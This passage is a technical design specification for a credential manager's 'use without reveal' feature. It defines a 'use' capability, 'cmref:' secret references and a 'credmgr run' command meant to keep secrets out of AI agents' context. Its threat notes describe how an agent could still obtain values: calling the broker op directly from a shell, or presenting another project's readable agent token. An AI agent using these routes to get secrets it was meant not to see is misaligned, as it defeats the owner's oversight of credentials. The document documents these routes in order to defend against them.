<!-- artifact-hardened: NOT HARDENED — second pass (adversarial review applied) on 2026-11-27 for ADR-177; awaiting the operator's answers to its open questions and a hardening pass before any code is written. -->

# Use without reveal: the `use` capability, `cmref:` references and `credmgr run`

**Status.** Nothing in this document is built. There is no `use` capability (`crates/core/src/registry.rs:311-319`
lists seven, `use` is not one), no `cmref` string anywhere in `v2/crates`, no `run` subcommand
(`crates/cli/src/main.rs:117-189`), and no MCP tool beyond the 22 in `crates/mcp/src/tools.rs:451-640`. Today an agent
that needs a secret calls `credmgr_get` (`entry.reveal`), and the value enters its model's context, transcript and
provider logs (known risk K-25, finding F01; ADR-153 item 3). This document decides: the place of `use` in the
capability lattice and in the pure rules of `crates/core`; one per-node policy field and one vault setting that
control it; the formal grammar of a reference; the exact behaviour of `credmgr run`; five broker operations (111 →
116; 117 once ADR-179's `audit.acknowledge_gap` lands too) with their wire shapes, two new MCP tools (22 → 24) and
the rewritten `credmgr_get` description; the threat model; the upgrade rules; the tests and the build order for
register row S01. It leaves open (§9) the product choices for the operator, among them whether an MCP tool that runs
commands should exist at all (recommended: not in 2.0.0) and whether 2.0.0 ships the smaller variant of §8.3.

**What `use` is, in one sentence, after review.** The broker cannot tell `credmgr run` from any other program that
speaks its socket (§6.2), so `use` is enforced as a **capability, an approval rule and an audit trail**, and the value
is kept out of the **MCP channel**; it is not a guarantee that a process the agent controls never receives the value
(§6.3).

## Scope and non-goals

In scope: local agents (Claude Code, Cursor, Codex, Gemini CLI and anything else that can start a process on this
Mac) and the owner's own terminal. ADR-153 phase 1, ADR-174 items 1 and 3, ADR-177 item 2.

Not in scope, and not promised here:

- **A verified executor.** `credmgr run` is a client like every other; the broker cannot prove which program asked
  (§6.2). Binding values to a code-signed executor needs Developer ID signing and the peer identity contract of
  28_IPC_AND_PEER_IDENTITY.md; it is later work, named in §6.
- **Remote or cloud agents**, templated provider calls, exec profiles (ADR-153 phase 5). No network surface is added:
  the broker still has no listening socket and no HTTP client (ADR-019, ADR-025, `17_AIRLOCK_AND_LLM.md §1`).
- **Agent-token scope and owner-token binding** themselves. They are specified in 30_TOKENS_AND_AGENT_SCOPE.md; this
  document only adds `use` to the set of capabilities a token may carry and states how `run` behaves under each
  identity (§3.2).
- **A plaintext `.env` export.** Still declined (ADR-174 item 3); `credmgr run` is the path, and this document is
  what makes that answer true.

## Today in code

| What | Where | What it means for this design |
|---|---|---|
| Seven capabilities | `crates/core/src/registry.rs:311-319` | `Use` is a new eighth variant |
| `agentAccess` values | `crates/core/src/registry.rs:104-111` | unchanged; `agentSecrets` is a second, independent field |
| `NodePolicy` and its defaults | `crates/core/src/registry.rs:201-246` | the new field must be absent-means-old-behaviour, written only when non-default |
| `resolve()`, R1 blocks only `reveal`/`update` | `crates/core/src/access.rs:181-185` | R1 must block `use` too |
| An entry grant implies `list` for its entry when it holds `read`/`reveal` | `crates/core/src/access.rs:115-127` | extended to `use` |
| The agent capability ceiling | `crates/brokerd/src/scope.rs:68-80` (cwd), `:159-172` (token), `:276-295` (cwd scope takes its own node's `agentAccess`), `:297-307` (unknown cwd: Global, `list`) | the table moves into core and gains `agentSecrets` |
| `entry.reveal` | `crates/brokerd/src/ops.rs:4592-4673` | the model for `entry.use`: capability check, `resolve_for_entry`, R1 approval path, security level, second factor, confirmation last |
| `totp.code` never takes the approval path, because that path stages the seed | `crates/brokerd/src/ops.rs:4741-4848`, comment at `:4770-4778` | the `?totp` modifier must not use it either |
| Approval request key: node plus token public id, or a digest of the token | `crates/brokerd/src/ops.rs:1250-1263` | the requester key for "first use in this session" |
| Security level decides agent reveal approval by sensitivity | `crates/core/src/registry.rs:177-186`, `crates/brokerd/src/ops.rs:1503-1516` | applied to `use` with a session memory (§3.6) |
| Short reference numbers: `ManifestEntry.ref`, vault-global, from 1000 | `crates/store/src/manifest.rs:33-34`, `crates/brokerd/src/state.rs:672` | usable in `cmref:#1042` |
| …continued past the highest on disk at load, but no `deletedRefs` ledger | `crates/brokerd/src/state.rs:2328-2335`, `crates/brokerd/src/state/durable.rs:426-429` | a removed highest number can be issued again after a restart; numeric references need the ledger first (§2.4) |
| `entry.get_by_ref` resolves a number among listable entries only | `crates/brokerd/src/ops/quick_ops.rs:451-475` | the same no-oracle rule for references |
| One canonical form for names | `crates/core/src/names.rs:106` (ADR-084) | how a reference compares node labels, entry names, aliases and field labels |
| Field ids are `f_` + 8 lowercase hex | `crates/core/src/fields.rs:379-396` | the stable way to name a field |
| Labels are free text, may be empty or repeated | `08_FIELD_MODEL.md §2`; the CLI's picker refuses two matches, `crates/cli/src/fields.rs:92-133` | a label in a reference can be ambiguous; the rule is §2.5 |
| The `.env` parser | `crates/core/src/dotenv.rs:1-40` | reused for `--env-file`; `KEY=cmref:#1042` keeps its `#` (a `#` starts a comment only after white space) |
| The CLI sends `CREDMGR_TOKEN` on every request | `crates/cli/src/main.rs:740-750` | `run` must strip it from the child (§3.4) |
| A project login's fixed capability set; the owner's login holds all seven | `crates/brokerd/src/ops.rs:2575-2586`, `:2525-2534` | the project login gains `use` (U-10); the owner gains it by U-3's closure |
| Node ids are `[a-z0-9][a-z0-9_-]{0,15}`, not a fixed pattern (capped at the envelope header width of 16 bytes since S29); the app generates `n_` + 12 hex | `crates/core/src/registry.rs:25`, `:36-50`; `apps/desktop/src/vault/actions/write.ts:457-465`; `crates/core/src/envelope.rs:104-116` | R-6 matches ids exactly, whatever their shape |
| Entry ids are `e_` + 12 hex | `crates/brokerd/src/ops.rs:1688-1694` | the id form of R-3 |
| `whoami` answers `node`, `capabilities`, `reachable`, `level`; no agent-token id | `crates/brokerd/src/ops.rs:3697-3703` | §4.5 adds the token's public id so an agent can pass it to `credmgr run --agent` |
| The approval request key of a token-less caller is its node plus a hash of "no token": every token-less process in one folder shares it | `crates/brokerd/src/ops.rs:1250-1258` | session memory (RUN-14) is not offered to token-less callers |
| I-13 requires every `FORBIDDEN_OPS` entry that is a real op to be `human_only` in `ops.json` | `crates/mcp/tests/i13_tool_registry.rs:394-425` | `entry.use` (class `executor`) on the list needs that test amended (§5.5) |
| Agent tokens are refused tag writes; logins (owner and project) are not | `crates/brokerd/src/ops/tags_ops.rs:55` | — (cited by 35) |
| `credmgr get` resolves a name with `entry.list` then `search` | `crates/cli/src/main.rs:1721-1768` | references move this resolution into the broker |
| Cross-node denials trip the anomaly alarm at 5 in 10 minutes | `crates/brokerd/src/rate_limit.rs:13-14`, `:33-43` (ADR-156) | `use` denials count; a burst rule is added (§3.8) |
| An audit record holds one node and one entry | `crates/store/src/audit.rs:66-98` | one record per resolved item (§3.9) |
| The forbidden MCP list and I-13 | `crates/mcp/src/tools.rs:646`, `crates/mcp/tests/i13_tool_registry.rs:21-32` | `entry.use` joins it (§5.4) |
| `credmgr_get`'s description teaches reveal | `crates/mcp/src/tools.rs:481-491` | replaced (§5.3) |

---

## 1. The `use` capability

### 1.1 What it is

**U-1.** `use` lets a caller obtain a value **through `entry.use` only**, an op that no MCP tool reaches (§5.5) and
whose intended client is `credmgr run`, which hands the value to a child process and not to its own output (§3). The
broker cannot verify that the client is `credmgr run` (§6.2): `entry.use` returns the value to **whichever process
sends it**, and an agent with a shell can be that process (T-8). What `use` withholds is every other value-bearing
answer (`entry.reveal`, `totp.code`, the MCP tools), field labels (those need `read`), and TOTP seeds (never, under any
capability). `use` gives no field label, no value in any other op, and no TOTP seed.

**U-2. Wire spelling** `"use"` (`Capability::Use`, serde lowercase, like the other seven).

### 1.2 The lattice

**U-3. `reveal` implies `use`.** Anything a caller may see it may also inject. Implemented as a closure in core,
`credmgr_core::access::implied(c: Capability) -> &'static [Capability]`, with `implied(Reveal) = [Use]` and every
other capability implying nothing new at node level. Every check of "holds `use`" is "holds `use` or `reveal`", in
`BrokerScope::holds` and in grant matching (U-6), never written twice.

**U-4. `use` implies nothing.** Not `reveal`, not `read` (labels are `read`-level metadata, `06_ACCESS_GRAPH.md §3`),
not `list`. A caller that holds `use` without `list` can resolve a reference it was handed but cannot enumerate one;
a caller that holds `use` without `read` cannot learn labels (§2.6, §4.1).

**U-5. `use` is blocked by a lock exactly as `reveal` is.** R1 (`crates/core/src/access.rs:181-185`) becomes
`matches!(capability, Reveal | Use | Update)`. A locked vault or node therefore answers `use` with R1, which takes the
approval-on-demand path (§3.6) for a target that would otherwise be reachable, as `entry.reveal` does today.

**U-6. Grants.** A grant scope may contain `use` (node grants and entry grants). A grant whose scope contains `reveal`
matches a `use` request (U-3 applied in `has_matching_grant`). A grant holding only `use` never matches `reveal`.
An **entry grant whose scope holds `use`** also implies `list` for exactly its entry, extending ADR-172 item 2's rule
(`crates/core/src/access.rs:119-124`): `matches!(c, Read | Reveal | Use)`. `grant.create` accepts `use` in a requested
scope for both target kinds; the gates are unchanged (owner login, `admin` on the exposed node, a fresh second factor
where enrolled, a presence proof over the exact request, ADR-172/ADR-174 items 5-6; an entry grant must expire within
90 days).

### 1.3 Where an agent's `use` comes from: `agentSecrets`

**U-7. A new per-node policy field** `NodePolicy.agent_secrets: AgentSecrets`, wire `agentSecrets`, values `"reveal"`
and `"use"`. It is independent of `agentAccess` (which says how much an agent may do) and only says whether an agent
that may obtain a value may **see** it.

**U-8. The agent ceiling, moved into core** as `credmgr_core::access::agent_ceiling(access, secrets) -> Vec<Capability>`
(pure; `crates/brokerd/src/scope.rs:68-80` calls it instead of its own table):

| `agentAccess` \ `agentSecrets` | `reveal` | `use` |
|---|---|---|
| `read-write` | `list, read, reveal, use, create, update` | `list, read, use, create, update` |
| `read-only` | `list, read, reveal, use` | `list, read, use` |
| `none` | — | — |

`notes` and `admin` stay out of every agent ceiling. The token ceiling (`scope.rs:159-172`) intersects a token's own
set with this table, so narrowing `agentSecrets` to `use` takes `reveal` off every token on the node at the next
request, and widening it never adds `reveal` to a token that was not issued with it.

**U-9. The target node's `agentSecrets` binds too.** Today the ceiling is read from the caller's own node only
(`scope.rs:279-288`), so an agent reads Global through R3 under its own project's ceiling. For values that is not
enough: if the owner marks Global `use`, an agent of any project must not see Global's values. Rule: for an
agent-origin caller, `reveal` on a target node additionally requires that node's `agentSecrets == reveal`; otherwise
the request is treated as if the caller held `use` only. Pure function
`credmgr_core::access::agent_may_see(target: AgentSecrets) -> bool`, called by the broker wherever it checks `reveal`
for an agent (`entry.reveal`, `totp.code`, the shell's copy path). This only ever narrows. It matches ADR-140's rule
that the level of the node being read applies.

**U-10. Who is an agent here** is unchanged: `Origin::Agent` (a cwd-scoped caller or an agent token). The owner's
login, a project login (ADR-174 item 4) and the native shell are not bound by `agentSecrets`. A project login
(`Origin::Cli`, `crates/brokerd/src/scope.rs:112-118`) gains `use` beside `reveal` in its fixed set
(`crates/brokerd/src/ops.rs:2575-2586`).

**U-11. Agent tokens** (ADR-164) may be issued with `use`: the issuable set becomes `list, read, reveal, use, create,
update`. Issuing `use` alone is how the owner hands a CI job a credential that can inject but not print. The naming
and scope rules of tokens are 30_TOKENS_AND_AGENT_SCOPE.md's; this document adds only the capability.

### 1.4 Defaults

**U-12. Upgrade: nothing silently stops, nothing silently widens.** A registry written before this change has no
`agentSecrets` key. Absent reads as `reveal` (`#[serde(default = "AgentSecrets::legacy")]`), and the field is written
only when it is not `reveal` (`skip_serializing_if`), so every older registry re-serialises byte for byte and its
signature still verifies (the `alpha6_golden` discipline, `crates/store/src/manifest.rs:52-60`). Consequences: every
agent that could reveal still can; it can now also `use`, which is strictly less than what it had (U-3); no
capability appears where there was none.

**U-13. New nodes default to `use`** (ADR-174 item 1). `node.create` (`crates/brokerd/src/ops.rs:6229`, today
`NodePolicy::default()` at `:6318`) writes `agentSecrets` from the vault setting `vault.newNodeAgentSecrets` (U-15),
whose default is `use`. This holds for projects and sub-nodes alike, and for vaults created before this change: a
project created after the upgrade is use-only unless the owner changed the setting. Global and existing nodes keep
what they have.

**U-14. A use-only agent's refusals say what to do.** On a use-only node, `entry.reveal` and `totp.code` answer an
agent `capability_not_held` (`reveal`) with this `remedy`, so nothing fails without an actionable reason:
`"This project lets agents use secrets without seeing them. Reference it as cmref:<node>/<entry>[/<field>] and run
your command with: credmgr run -- <command>. The owner can allow agents to see values here (agentSecrets: reveal)."`

### 1.5 The settings

**U-15. Two switchboard settings** (`credmgr_core::settings::SETTINGS`, ADR-155):

| id | scope | values | default | weaker | stored |
|---|---|---|---|---|---|
| `node.agentSecrets` | project | `use`, `reveal` | per U-12/U-13 | `reveal` | `<node>.policy.agentSecrets` |
| `vault.newNodeAgentSecrets` | vault | `use`, `reveal` | `use` | `reveal` | `global.policy.appPrefs` beside the other vault settings |

Changing either toward `reveal` is a weakening change: the owner needs a presence proof (the widening rule of ADR-098
that `node.policy` already applies to `agentAccess`), and an agent never files a request for it on its own node
(ADR-155 amendment item 3: an agent never asks for more of its own access; refused `capability_not_held` `admin`, not
queued). Changing toward `use` applies at once, from the owner or from an agent holding `update` on its own node. The
LLM knowledge base (`docs/LLM_KB.md`, generated) gains both rows.

### 1.6 Exact changes to `crates/core`, and their tests

**U-16. Code changes.** (a) `Capability::Use`. (b) `access::implied`. (c) R1 blocks `Use`. (d) `has_matching_grant`:
a grant scope satisfies `capability` when it contains it or, for `Use`, contains `Reveal`; the entry-grant implied
`list` covers `Use`. (e) `registry::AgentSecrets` and the `NodePolicy` field. (f) `access::agent_ceiling` and
`access::agent_may_see`. (g) `cmref` module (§2), pure. `resolve()` otherwise keeps its precedence and stays I/O-free.

**U-17. The matrix gains a capability dimension.** The existing 8×8 node matrix (`crates/core/tests/access_matrix.rs`)
is unchanged and must still pass. A new table-driven file `crates/core/tests/use_matrix.rs` asserts, exhaustively:

- **Ceiling table:** 3 `agentAccess` × 2 `agentSecrets` × 8 capabilities = 48 cells, each exactly as U-8.
- **Lock dimension:** 8 capabilities × {unlocked, vault locked, node locked} on the worked graph's `a` reading itself:
  R1 for `reveal`, `use`, `update`; allow (R2) for the other five.
- **Grant dimension:** grant scopes {`[use]`, `[reveal]`, `[read]`, `[use, read]`} × target kinds {node, entry} ×
  requested capability {`list`, `read`, `reveal`, `use`} from `x` to `b`'s entry: `[use]` allows `use` and (entry
  target only) `list` of that entry and nothing else; `[reveal]` allows `reveal`, `use` and entry-target `list`.
- **Target secrets:** `agent_may_see(use) == false`, `agent_may_see(reveal) == true`.

**U-18. Property tests** added to `crates/core/tests/properties.rs` (1,000 cases each):

- **P12 reveal ⇒ use:** for every generated context, subject and target, `resolve(…, Reveal).is_allow()` implies
  `resolve(…, Use).is_allow()`.
- **P13 use ⇏ reveal:** for every generated registry in which no grant scope contains `Reveal`, adding `Use` to any
  grant never turns a `Reveal` decision from deny to allow.
- **P14 ceilings never see under `use`:** `agent_ceiling(a, AgentSecrets::Use)` never contains `Reveal`, for every `a`.
- **P15 an entry `use` grant lists only its entry:** extends `crates/core/tests/isolation_i17.rs`'s independent
  re-derivation (one grant in three already an entry grant) so that a `use` scope is generated and every `Allow` is
  still justified independently over 10,000 cases.

---

## 2. References: `cmref:`

### 2.1 What a reference is

**R-1.** A reference is a short text that **names** one field of one entry (or one entry's only field) so that the
broker can find it for a caller that holds `use`. It contains no secret and no part of one. It is safe in a file, a
prompt, a log, a commit, an issue or a chat. What it does carry is names: a node's label and an entry's name are
visible to anyone who reads it, as they are to anyone who runs `credmgr list` in that scope. For a node whose names are
private (ADR-083), or for a repository that is public, the id form (R-3) carries nothing but opaque ids.

### 2.2 Grammar

**R-2. Formal grammar** (ISO 14977 EBNF; terminals in quotes; `%xNN` is a byte):

```ebnf
reference   = scheme , body , [ "?" , modifier ] ;
scheme      = "cmref:" ;                       (* compared ASCII-case-insensitively; written lowercase *)
body        = number-ref | path-ref ;
number-ref  = "#" , digit , { digit } , [ "/" , field ] ;
path-ref    = node , "/" , entry , [ "/" , field ] ;
node        = segment ;
entry       = segment ;
field       = segment ;
segment     = seg-char , { seg-char } ;
seg-char    = unreserved | pct-encoded ;
unreserved  = ? any Unicode scalar value except "/", "?", "#", "%", white space (Unicode White_Space),
                the controls U+0000-U+001F and U+007F-U+009F, and the characters names.rs treats as
                invisible (is_invisible_control) ? ;
pct-encoded = "%" , hex , hex ;                (* one byte; the decoded segment must be valid UTF-8 *)
modifier    = "totp" ;                         (* lowercase only; other names are reserved and refused *)
digit       = "0" | "1" | "2" | "3" | "4" | "5" | "6" | "7" | "8" | "9" ;
hex         = digit | "a" | "b" | "c" | "d" | "e" | "f" | "A" | "B" | "C" | "D" | "E" | "F" ;
```

**R-3. The canonical forms** a tool emits (`credmgr ref --cmref`, the app's Copy reference, `entry.refs`):

- name form `cmref:<node label>/<entry name>[/<field label>]`, each segment percent-encoded where R-2 requires;
- id form `cmref:<node id>/<entry id>[/<field id>]`, e.g. `cmref:n_3f9a01bc2d4e/e_4f2a7c10b9d1/f_1a2b3c4d`;
- number form `cmref:#1042[/<field>]`.

**R-4. Limits.** A whole reference is at most 1,024 bytes; a decoded segment at most 256 bytes and non-empty; a
number at most 10 digits and at most `u32::MAX`. Anything else is not a reference that parses (R-11).

**R-5. Escaping is percent-encoding only.** A label containing `/`, `?`, `#`, `%` or white space is written with
`%2F`, `%3F`, `%23`, `%25`, `%20` (and so on). Quoting with `"…"` or backslashes is not part of the grammar.
Recommended because a reference passes through several quoting layers (a shell, a `.env` parser, YAML, JSON); a
percent-encoded reference needs no quotes in any of them unless it contains non-ASCII text. Rejected: shell-style
quoting inside the reference, which is reinterpreted by every layer it passes through.

### 2.3 How a reference resolves

Resolution is done by the broker only, by `credmgr_core::cmref::parse` (pure) followed by a lookup in `ops.rs`; no
client resolves names.

**R-6. Node segment.** The segment is split on the literal `/` of R-2 **before** percent-decoding, so a decoded `%2F`
is part of a label and never a separator. First an exact, byte-equal match on a node id (ids are
`[a-z0-9][a-z0-9_-]{0,15}`, `crates/core/src/registry.rs:36-50`; the app's are `n_` + 12 hex). Otherwise the label,
compared with `canonical_name` (ADR-084: NFKC, lower-case, invisible characters dropped, look-alikes folded). Node
labels are unique canonically, so at most one node matches. An id match always wins over a label match; because a
label may itself look like another node's id, the canonical forms a tool emits (R-3) use the id form wherever the
reference is written into a file, and `entry.refs` reports both. Only nodes the caller can reach are candidates at all
(R-11), so an id/label collision can never route a reference into an unreachable node. `orphan` and the Orphaned node never resolve (R0): the answer is `not_found`.

**R-7. Entry segment.** First an exact match on an entry id. Otherwise the entry name, then an alias (ADR-121), each by
`canonical_name`. Names and aliases are unique canonically within a node (ADR-084, ADR-121), so at most one entry
matches. Two entries of the same name in different nodes are different references: the node segment is mandatory.
There is no node-less form (rejected: resolving `cmref:STRIPE_KEY` across every reachable node is an ambiguity the
caller cannot see and a cross-node existence probe).

**R-8. Field segment.** First an exact match on a field id. Otherwise the label: exact byte equality first; if none,
equality of `canonical_name`. Exactly one field must match. Labels are encrypted with values, so this step happens
after the broker opens the entry (an unlocked node, or at the moment an approval is decided, §3.6).

**R-9. No field segment.** The entry's only field. An entry with more than one field and no field segment is refused
(R-11) with the field count and the field ids (opaque), never the labels unless the caller holds `read`.

**R-10. The `totp` modifier.** `?totp` resolves to the **current six-digit code** computed from the named field, which
must be a TOTP seed (`fields::effective_type == TotpSeed`, as `crates/brokerd/src/ops.rs:4813-4817` requires today).
A field typed as a TOTP seed **without** `?totp` is refused: `entry.use` never hands out a seed, to anyone, under any
modifier. `?totp` on a field that is not a seed is refused. An agent on a Strict node gets no code (as `totp.code`,
`ops.rs:4782-4799`).

**R-11. Refusals** (no new wire code): a string that starts with the scheme and does not parse, an unknown modifier,
an ambiguous field, a missing field segment on a multi-field entry, a seed without `?totp` → `malformed_request`
naming the reference's position in the request and the rule, never a label or value. No such node, no such entry, no
such field, a node the caller cannot reach, an entry it can neither list nor use, a private node's name form (R-13)
→ `not_found` with **the same text in every case** (`"no usable secret at that reference"`), so a reference into
another project and a reference to nothing are indistinguishable (I-41). An entry the caller **can list** (node-level
`list`, or the implied `list` of an entry grant) but does not hold `use` on → `capability_not_held` (`use`); this
tells the caller nothing it could not learn from `entry.list`. An entry reachable only through an entry grant is the
only entry of its node the caller can name: every sibling answers `not_found`, never `capability_not_held`. The order
of checks is fixed: parse, then node reachability, then entry (listable or usable), then capability, then field, so a
caller learns about a field only on an entry it may already use.

### 2.4 Number references

**R-12.** `cmref:#1042` resolves the entry whose `ManifestEntry.ref` is 1042 among the entries the caller could list
(the rule of `entry.get_by_ref`, `crates/brokerd/src/ops/quick_ops.rs:451-475`), and then applies R-8 to R-11. A
number survives `entry.move` (`crates/brokerd/src/state/move_entry.rs:509`) and renames; a path does not.

**Precondition, built in step S01-b (§8.2):** numbers are not yet guaranteed never to be reused. `next_ref` continues
past the highest number on disk (`durable.rs:426-429`) but there is no `deletedRefs` ledger (`state.rs:2328-2332`), so
if the entry holding the highest number is removed for good, a restart can issue that number again, and a committed
`cmref:#1042` would then inject a different secret into a command. Until the vault records retired numbers (a signed
`retiredRefHighWater` in the registry, raised whenever an entry with a number at or above it ends), `entry.use`
refuses number references with `malformed_request` (`"number references need this vault to record retired numbers;
use the name or id form"`).

### 2.5 Private names

**R-13.** For a caller that is not the owner on a node with `privateNames` (ADR-083): `entry.refs` contributes no row
for that node (as `search` contributes none, `ops.rs:4562-4566`); a name-form or number-form reference into it answers
`not_found` (resolving a name would confirm it exists); an id-form reference resolves normally if the caller holds
`use`. The owner hands such a reference to the agent (for example in the project's env file of references).

### 2.6 What resolving returns, and to whom

**R-14.** `entry.refs` (§4.1) returns references and names, never a value: a caller holding `list` learns entry names
and number references; a caller also holding `read` learns field ids and labels; a caller with neither learns nothing.
`entry.use` (§4.2) returns values to its caller, which is meant to be `credmgr run`; the agent sees them only if the
child process prints them (§3.7).

---

## 3. `credmgr run`

```text
credmgr run [--agent PUBLIC_ID] [-e NAME=VALUE]... [--env-file PATH]... [--template SRC=VAR]...
            [--stdin REF] [--fd N=REF]... [--no-mask] [--timeout DURATION] [--wait DURATION]
            [--json-errors] -- COMMAND [ARG]...
```

### 3.1 Sources of references

**RUN-1. Inherited environment.** Every variable in `credmgr run`'s own environment whose value, after trimming ASCII
white space, starts with the scheme (R-2) is a reference. It is resolved and the child gets the value under the same
name. A value that starts with the scheme and does not parse stops the run (exit 125, RUN-15): a broken reference is
never passed through as text.

**RUN-2. `-e NAME=VALUE`.** `NAME` must match `[A-Za-z_][A-Za-z0-9_]*`. If `VALUE` is a reference it is resolved;
otherwise it is passed through as given. Never put a secret here (it is in argv). A `VALUE` that starts with `cmt_` or
`cma_` (a bearer, ADR-164) is refused (exit 125): `run` never passes a CredMgr bearer to a child (RUN-9).

**RUN-3. `--env-file PATH`.** Parsed with `credmgr_core::dotenv` (the grammar of `crates/core/src/dotenv.rs:10-40`,
including `export`, quotes and comments). A value that is a reference is resolved; any other value passes through
unchanged, so one file can carry `PORT=8080` beside `DATABASE_URL=cmref:acme/db/url`. A file of references is safe to
commit (R-1). A value that starts with `cmt_` or `cma_` is refused (exit 125), as in RUN-2. Precedence when a name appears twice: `-e` over `--env-file` (later files over earlier) over the
inherited environment.

**RUN-4. `--template SRC=VAR`.** `SRC` is a text file. It is rendered and written to a new file whose path the child
gets in the environment variable `VAR`. Template syntax, exactly:

- a placeholder is `{{`, optional spaces or tabs, one reference (R-2), optional spaces or tabs, `}}`;
- `\{{` writes a literal `{{`; no other escape exists, and a `{{` that does not start a well-formed placeholder stops
  the run (exit 125) rather than being written as is;
- there are no filters, conditions, loops or includes; the value is inserted byte for byte;
- the source is read as UTF-8; at most 1 MiB; at most 256 placeholders.

The output file: created in a new directory `$TMPDIR/credmgr-run-<pid>-<16 random hex>/` made with mode `0700`, the
file opened with `O_CREAT | O_EXCL | O_NOFOLLOW` and mode `0600`, written, `fsync`ed, closed before the child starts.
It is deleted when the child exits, and when `credmgr run` receives SIGINT, SIGTERM, SIGHUP or SIGQUIT (after the child
has been signalled and has exited, or after the 10-second grace of RUN-13): overwritten with zeros **through the
descriptor `run` itself created and still holds** (never by reopening the path), then unlinked, then the directory
removed. On APFS the overwrite is best effort and does not reach earlier copies of the blocks (copy-on-write); it is
not a promise. It cannot be deleted if `credmgr run` is killed with SIGKILL or the machine stops; on every start,
`credmgr run` sweeps `$TMPDIR` for directories named `credmgr-run-<pid>-<16 hex>` whose `<pid>` is not a live process
and **only unlinks** what it finds: it `lstat`s each candidate, refuses anything that is not a real directory owned by
the user with mode `0700`, removes only regular files directly inside it whose name is the template file name, never
follows a symlink, never descends further, and **never overwrites** a file it did not create in this run (a planted
hard link to, say, an SSH key would otherwise be zeroed; T-14). The file is readable by every process of the same user
while it exists (§6, T-3).

**RUN-5. `--stdin REF`.** The resolved value is written to the child's standard input, then the pipe is closed.
**`--fd N=REF`** (`3 ≤ N ≤ 63`): the value is written into an anonymous pipe that the child receives as file
descriptor `N` (readable as `/dev/fd/N`), then the write end is closed. Both suit programs that take
`--password-file /dev/fd/3` or read a secret from stdin, and keep the value out of the environment.

### 3.2 Who resolves, under whose identity

**RUN-6.** `credmgr run` collects every reference, then sends **one** `entry.use` request (§4.2) carrying all of them.
The broker resolves each under the identity of the request, exactly as for every other op (`06_ACCESS_GRAPH.md §4`):

Which credential `run` presents, in this order: `--agent <public id>` (reads the token file at the path `credmgr_paths::StatePaths` gives for `agents/<public id>.token`, never a path `run` builds itself, with the
exact rules of `credmgr mcp --agent`, 30_TOKENS_AND_AGENT_SCOPE.md A-7 and A-7a: a missing, unreadable, malformed or `cmt_` file
stops the run, exit 125, and never falls back; `--agent` given together with a `CREDMGR_AGENT_TOKEN` in the environment is refused as ambiguous, exit 125; with `--agent`, a `CREDMGR_TOKEN` in the environment is not presented); else `CREDMGR_AGENT_TOKEN` when it holds a well-formed `cma_` value;
else `CREDMGR_TOKEN` (an owner or project login, or a `cma_` value placed there); else nothing. `--agent` exists
because a per-project MCP entry hands the token to the MCP server, not to the agent's shell (30 A-8): without it, an
agent connected the recommended way would run `credmgr run` with no token at all.

| Started by | What `run` presents | Identity the broker resolves under |
|---|---|---|
| an agent connected with an agent token (30 A-6…A-9) | `--agent <public id>` (the id is in the MCP entry and in `credmgr_whoami`, §4.5), or `CREDMGR_AGENT_TOKEN` | `Origin::Agent` at the token's one node; capabilities = the token's set ∩ U-8; nothing outside that node, not Global, not a grant (ADR-164 item 2); refused with `node_access_denied` when presented from a folder that belongs to a different project (30 A-15, RUN-7a) |
| an agent with no token, in a registered project folder, vault setting `vault.folderScope = scope` (vaults made before 2.0.0, 30 A-10) | nothing | `Origin::Agent` at that project (`scope.rs:276-295`), ceiling U-8; `whoami` carries the `folder_scope_deprecated` warning (30 A-11) |
| the same, with `vault.folderScope = recognise` (every vault created by 2.0.0, 30 A-10) | nothing | Global with `list` only: it resolves **nothing** (no `use`); the refusal's remedy names `credmgr agent connect` |
| a process with no token outside every project folder | nothing | Global with `list` only (`scope.rs:297-307`): it resolves **nothing** |
| the owner, inside `credmgr session` (30 B-1 `wrapper`) or in a terminal where `credmgr unlock --export` ran (`terminal`) | `CREDMGR_TOKEN` | the owner's login, honoured only if 30's binding holds for `run`'s own process. `run` is itself the peer: it is honoured as a trusted `credmgr` on the path (30 B-5), and the processes between it and the anchor must pass B-5 — the session's direct child is pre-approved, a shell whose executable is listed in `/etc/shells` passes, any other program (an AI agent the owner started in that terminal, `npm` calling `credmgr run`) triggers 30 B-6's Touch ID prompt showing its full path, or the refusal where no presence key exists. So `credmgr session -- credmgr run -- cmd` and `run` typed at a shell prompt in a bound terminal work |
| the owner's project login (ADR-174 item 4) | `CREDMGR_TOKEN` | that project only, honoured only from a working directory inside its registered folders **and** inside its process binding (30 A-13, B-7) |
| a child of `credmgr session` that is not `run` | `CREDMGR_TOKEN` inherited from the session | it holds the session login under 30 B-5 as above: the direct child is pre-approved, `/etc/shells` shells pass, any other program asks for Touch ID showing its full path |
| anything started by `credmgr run` (its child, and everything below) | nothing: `run` strips every bearer (RUN-9) | **a `credmgr run` process is a barrier** (30 B-5): a walk from a process below it fails, so nothing started by `credmgr run` has standing for an owner login — not even a shell, and a `credmgr` process above the requester whose argv cannot be read counts as `run` (fail closed), while a trusted `credmgr` that is itself the requester passes; I-38e (30). An agent token or a project's folder scope is unaffected by the barrier: a child that holds an agent token by other means (a vault entry it was given by reference) is scoped by that token like any other caller |

**RUN-7. `run` is not a way around the folder rule or the process binding.** `entry.use` is an ordinary op: the
broker identifies the peer (`credmgr run`'s own process: its uid, pid and working directory) and resolves scope before
dispatch, as for `entry.reveal`. A project login used from outside its folders is refused (`session_expired`,
`anomaly.project_login_wrong_folder`) for `entry.use` as for any op (`crates/brokerd/tests/adr174_k6.rs`). A bound
owner login presented by a process outside its binding is refused (`session_expired`,
`anomaly.login_outside_its_process`, 30 B-4), and one presented through a non-shell program meets 30 B-6, exactly as
for `credmgr get`. `run` adds no exemption of its own, and it is a **barrier** for owner logins (30 B-5): nothing
started by `credmgr run` has standing for an owner login, even a shell, and an unreadable argv counts as a barrier.
`run` as the requesting peer is the trusted `credmgr` 30 B-5 lists: 30 B-5 states that the barrier applies to
processes below a `credmgr run` process (its children and their descendants) and not to `credmgr run`'s own request.
The child process never talks to the broker on `run`'s behalf and never
receives a bearer (RUN-9), so nothing the child does can borrow the identity `run` used.

**RUN-7a. `--agent` does not widen what an agent can reach.** The token file is readable by every process of the same
user (30 A-6, accepted there as AR-8), and token public ids sit in committed MCP entries (30 A-8). So any same-user
process that knows another project's public id can present that token through `credmgr run --agent`, exactly as it
could through `credmgr mcp --agent` or by reading the file. `run` adds no listing of token files and no default token.
The broker already records an agent token presented from a folder registered to another project
(`anomaly.agent_token_workdir_mismatch`, `crates/brokerd/src/scope.rs:196-206`). 30 A-15 goes further: it refuses the
request for every op with `node_access_denied`, records `anomaly.agent_token_workdir_mismatch` with `decision: "deny"`,
